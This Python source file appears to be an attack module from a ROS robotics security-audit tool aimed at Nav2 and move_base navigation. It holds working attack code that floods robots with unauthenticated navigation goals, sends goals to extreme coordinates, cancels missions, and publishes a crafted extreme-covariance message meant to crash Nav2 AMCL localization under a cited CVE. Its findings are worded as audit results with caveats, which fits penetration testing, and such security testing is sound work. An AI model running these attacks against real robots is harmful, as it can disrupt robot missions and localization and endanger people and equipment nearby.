"""ros_nav_attack: target the navigation stack (Nav2 in ROS 2 / move_base in ROS 1).

Unlike `ros2_action_hijack`, this module builds Nav2 goals and move_base publications. Action acceptance or a visible subscriber does not prove robot motion or mission completion.

Modes (`attack_mode`):
  - goal_flood       → send goals to random coordinates in a loop for
                       duration_seconds; physical robot response is not measured.
  - unsafe_goal      → send one goal to extreme coordinates (outside any map);
                       execution is not verified.
  - cancel_goal      → send and cancel a goal; mission state is not verified.
  - amcl_initialpose → (ROS 2 / Nav2) publish a PoseWithCovarianceStamped with
                       extreme covariance on /initialpose. An advisory describes
                       a possible crash in affected Nav2 AMCL versions
                       (CVE-2026-26011); this module neither identifies a vulnerable
                       version nor observes the remote process.

Report goal acceptance or visible readers as endpoint evidence, not confirmation of motion or physical effect.

Shared module (`ROS_VERSION="any"`): registered in both workers; select the rclpy/rospy branch through params.ros_version using lazy imports."""
from __future__ import annotations

import os
import random
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams

_MODES = {"goal_flood", "unsafe_goal", "cancel_goal", "amcl_initialpose"}


class RosNavAttackModule(AttackModule):
    MODULE_NAME = "ros_nav_attack"
    ROS_VERSION = "any"
    PHASE = "exploit"
    DEFAULT_DURATION = 10
    DESCRIPTION = "Attack navigation (Nav2/move_base): flood / unsafe / cancel goals · AMCL initialpose DoS (CVE-2026-26011)."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = ["attack_mode", "topic", "action_name", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if params.attack_mode and params.attack_mode not in _MODES:
            raise ValueError(f"attack_mode must be one of {sorted(_MODES)}")

    def run(self, params: TargetParams) -> AuditReportSchema:
        if params.ros_version == "1":
            return self._run_ros1(params)
        return self._run_ros2(params)

    # ── ROS 2 · Nav2 (action NavigateToPose) ────────────────────────────────
    def _run_ros2(self, params: TargetParams) -> AuditReportSchema:
        # AMCL mode does not use the navigation action: it publishes to /initialpose.
        if (params.attack_mode or "") == "amcl_initialpose":
            return self._run_amcl_dos(params)

        import rclpy
        from rclpy.action import ActionClient
        from nav2_msgs.action import NavigateToPose

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))
        mode = params.attack_mode or "goal_flood"
        action_name = params.action_name or params.topic or "/navigate_to_pose"
        self.log.info(f"Nav2 attack '{mode}' against {action_name} (domain {params.ros_domain_id})")

        def _goal(x: float, y: float):
            g = NavigateToPose.Goal()
            g.pose.header.frame_id = "map"
            g.pose.pose.position.x = float(x)
            g.pose.pose.position.y = float(y)
            g.pose.pose.orientation.w = 1.0
            return g

        rclpy.init()
        node = rclpy.create_node("rosario_nav_attack")
        try:
            client = ActionClient(node, NavigateToPose, action_name)
            if not client.wait_for_server(timeout_sec=8.0):
                return AuditReportSchema(
                    session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                    severity=Severity.INFO,
                    summary=f"No action server found on {action_name}",
                    findings=[Finding(
                        title=f"No navigation action server at {action_name}",
                        description="No accessible NavigateToPose server was detected in the domain.",
                        severity=Severity.INFO, confidence="potential",
                    )],
                    success=True,
                )

            def _send(goal):
                """Send a goal; return (accepted: bool, goal_handle)."""
                fut = client.send_goal_async(goal)
                rclpy.spin_until_future_complete(node, fut, timeout_sec=5.0)
                gh = fut.result()
                return bool(gh and gh.accepted), gh

            sent = 0
            accepted = 0
            cancelled = False

            if mode == "unsafe_goal":
                ok, _ = _send(_goal(1e6, 1e6))
                sent, accepted = 1, int(ok)
            elif mode == "cancel_goal":
                ok, gh = _send(_goal(random.uniform(0, 10), random.uniform(0, 10)))
                sent, accepted = 1, int(ok)
                if ok and gh is not None:
                    cfut = gh.cancel_goal_async()
                    rclpy.spin_until_future_complete(node, cfut, timeout_sec=5.0)
                    cancelled = cfut.result() is not None
            else:  # goal_flood
                end = time.time() + params.duration_seconds
                while time.time() < end:
                    ok, _ = _send(_goal(random.uniform(-50, 50), random.uniform(-50, 50)))
                    sent += 1
                    accepted += int(ok)
                    self.log.progress(
                        min(1.0, (params.duration_seconds - (end - time.time())) / max(params.duration_seconds, 1)),
                        f"flood · {sent} goals ({accepted} aceptados)",
                    )

            effect = accepted > 0
            if effect:
                desc = (f"The action server {action_name} accepted {accepted}/{sent} navigation "
                        f"goal(s) without authentication (mode {mode}). This confirms acceptance "
                        "by the server, not that the robot moved or completed the mission.")
                if cancelled:
                    desc += " A cancellation request was also accepted."
                finding = Finding(
                    title=f"Navigation goal accepted via {action_name}",
                    description=desc,
                    evidence=f"mode={mode} · goals_sent={sent} · accepted={accepted} · cancelled={cancelled}",
                    severity=Severity.CRITICAL, confidence="confirmed",
                )
            else:
                finding = Finding(
                    title=f"Goals sent to {action_name} without confirmed acceptance",
                    description=(f"Sent {sent} goal(s) in {mode} mode, but acceptance was not confirmed. "
                                 "The test does not determine whether rejection was due to permissions, "
                                 "validation, discovery, or server state."),
                    evidence=f"mode={mode} · goals_sent={sent} · accepted=0",
                    severity=Severity.HIGH, confidence="potential",
                )

            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=finding.severity,
                summary=f"Nav2 {mode}: {accepted}/{sent} goal(s) accepted on {action_name}",
                findings=[finding], success=True,
            )
        finally:
            try:
                node.destroy_node()
            except Exception:
                pass
            try:
                rclpy.shutdown()
            except Exception:
                pass

    # ── ROS 2 · AMCL initialpose DoS (CVE-2026-26011) ───────────────────────
    def _run_amcl_dos(self, params: TargetParams) -> AuditReportSchema:
        """Publish a PoseWithCovarianceStamped with extreme covariance to /initialpose.

        In vulnerable Nav2 AMCL (CVE-2026-26011), the filter clustering
        particles does not validate covariance before using it as an index → a
        negative index / out-of-bounds heap write → localization crashes with a
        single packet. The module identifies readers visible in the DDS domain,
        but does not attribute readers to a host/Nav2 version or observe delivery or
        process crash.
        """
        import rclpy
        from geometry_msgs.msg import PoseWithCovarianceStamped

        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))
        topic = params.topic or "/initialpose"
        self.log.info(f"AMCL initialpose DoS (CVE-2026-26011) against {topic} (domain {params.ros_domain_id})")

        rclpy.init()
        node = rclpy.create_node("rosario_amcl_dos")
        try:
            pub = node.create_publisher(PoseWithCovarianceStamped, topic, 10)
            # Wait up to 5s for a subscriber (AMCL) to appear.
            deadline = time.time() + 5.0
            while pub.get_subscription_count() == 0 and time.time() < deadline:
                rclpy.spin_once(node, timeout_sec=0.2)
            subs = pub.get_subscription_count()

            def _malicious() -> "PoseWithCovarianceStamped":
                m = PoseWithCovarianceStamped()
                m.header.frame_id = "map"
                m.pose.pose.orientation.w = 1.0
                # Set 6x6 covariance (36 floats) to an extreme value → index calculation
                # AMCL cluster index overflows (CVE-2026-26011).
                m.pose.covariance = [1.0e30] * 36
                return m

            sent = 0
            for _ in range(5):
                pub.publish(_malicious())
                sent += 1
                rclpy.spin_once(node, timeout_sec=0.2)
                time.sleep(0.2)

            effect = subs > 0
            if effect:
                severity = Severity.HIGH
                desc = (
                    f"Published {sent} PoseWithCovarianceStamped messages with extreme covariance "
                    f"(1e30) on {topic}; detected {subs} reader(s) in domain "
                    f"{params.ros_domain_id}. The host/version of those readers was not identified, and delivery was not "
                    f"verified. Advisory CVE-2026-26011 describes a possible crash in "
                    "affected Nav2 AMCL versions; this module does not identify a vulnerable version "
                    "nor observe the remote process."
                )
            else:
                severity = Severity.LOW
                desc = (
                    f"Attempted to publish {sent} messages with extreme covariance on {topic}, but did not "
                    "readers were observed in the domain during the test. This does not show that a "
                    "remote host accepts the messages."
                )

            finding = Finding(
                title=f"/initialpose payload test associated with CVE-2026-26011: {topic}",
                description=desc,
                evidence=f"topic={topic} · domain={params.ros_domain_id} · messages={sent} · covariance=1e30×36 · readers={subs} · version/crash unverified",
                severity=severity,
                confidence="likely" if effect else "potential",
            )
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=severity,
                summary=f"AMCL initialpose test payload: {sent} messages on {topic}, {subs} reader(s) observed",
                findings=[finding], success=True,
            )
        finally:
            try:
                node.destroy_node()
            except Exception:
                pass
            try:
                rclpy.shutdown()
            except Exception:
                pass

    # ── ROS 1 · move_base (/move_base_simple/goal + /move_base/cancel) ───────
    def _run_ros1(self, params: TargetParams) -> AuditReportSchema:
        mode = params.attack_mode or "goal_flood"
        # amcl_initialpose exploits Nav2 CVE-2026-26011 (ROS 2): not applicable to ROS 1.
        # Checked BEFORE importing rospy/geometry_msgs: the "not applicable" path does not
        # depend on the ROS environment. Do not silently fall back to goal_flood.
        if mode == "amcl_initialpose":
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary="amcl_initialpose does not apply to ROS 1 (it targets ROS 2 Nav2/AMCL)",
                findings=[Finding(
                    title="amcl_initialpose mode is not supported in ROS 1",
                    description=(
                        "The amcl_initialpose mode exploits CVE-2026-26011, specific to Nav2 AMCL (ROS 2). "
                        "Not applicable to a ROS 1 target (move_base). Use goal_flood/unsafe_goal/"
                        "cancel_goal to attack navigation in ROS 1."
                    ),
                    severity=Severity.INFO, confidence="potential",
                )],
                success=True,
            )

        import rospy
        from geometry_msgs.msg import PoseStamped

        os.environ["ROS_MASTER_URI"] = params.master_uri or f"http://{params.target_ip}:11311"
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        topic = params.topic or "/move_base_simple/goal"
        self.log.info(f"move_base attack '{mode}' against {topic}")

        def _pose(x: float, y: float) -> "PoseStamped":
            p = PoseStamped()
            p.header.frame_id = "map"
            p.header.stamp = rospy.Time.now()
            p.pose.position.x = float(x)
            p.pose.position.y = float(y)
            p.pose.orientation.w = 1.0
            return p

        rospy.init_node("rosario_nav_attack", anonymous=True)
        pub = rospy.Publisher(topic, PoseStamped, queue_size=10)
        time.sleep(1.0)

        sent = 0
        max_subs = 0
        if mode == "unsafe_goal":
            goals = [_pose(1e6, 1e6)]
        elif mode == "cancel_goal":
            goals = [_pose(random.uniform(0, 10), random.uniform(0, 10))]
            try:
                from actionlib_msgs.msg import GoalID
                cancel = rospy.Publisher("/move_base/cancel", GoalID, queue_size=10)
                time.sleep(0.3)
                cancel.publish(GoalID())
            except Exception:
                pass
        else:  # goal_flood
            goals = None  # duration loop

        end = time.time() + (params.duration_seconds if goals is None else 2)
        i = 0
        while time.time() < end:
            g = goals[i % len(goals)] if goals else _pose(random.uniform(-50, 50), random.uniform(-50, 50))
            pub.publish(g)
            sent += 1
            max_subs = max(max_subs, pub.get_num_connections())
            i += 1
            if goals and i >= len(goals):
                break
            time.sleep(0.2)

        rospy.signal_shutdown("nav attack complete")
        effect = max_subs > 0
        finding = Finding(
            title=f"Navigation goal injection on {topic}",
            description=(f"Published {sent} goal(s) on {topic} (mode {mode}) without authentication and "
                        f"detected {max_subs} subscriber(s); receipt or movement was not verified." if effect else
                        f"Attempted to publish {sent} goal(s) on {topic} without observing subscribers; "
                        "this does not demonstrate remote acceptance."),
            evidence=f"mode={mode} · goals={sent} · max_subscribers={max_subs}",
            severity=Severity.HIGH if effect else Severity.LOW,
            confidence="likely" if effect else "potential",
        )
        return AuditReportSchema(
            session_id=params.audit_session_id, module_name=self.MODULE_NAME,
            severity=finding.severity,
            summary=f"move_base {mode}: {sent} goals, {max_subs} subscriber(s)",
            findings=[finding], success=True,
        )
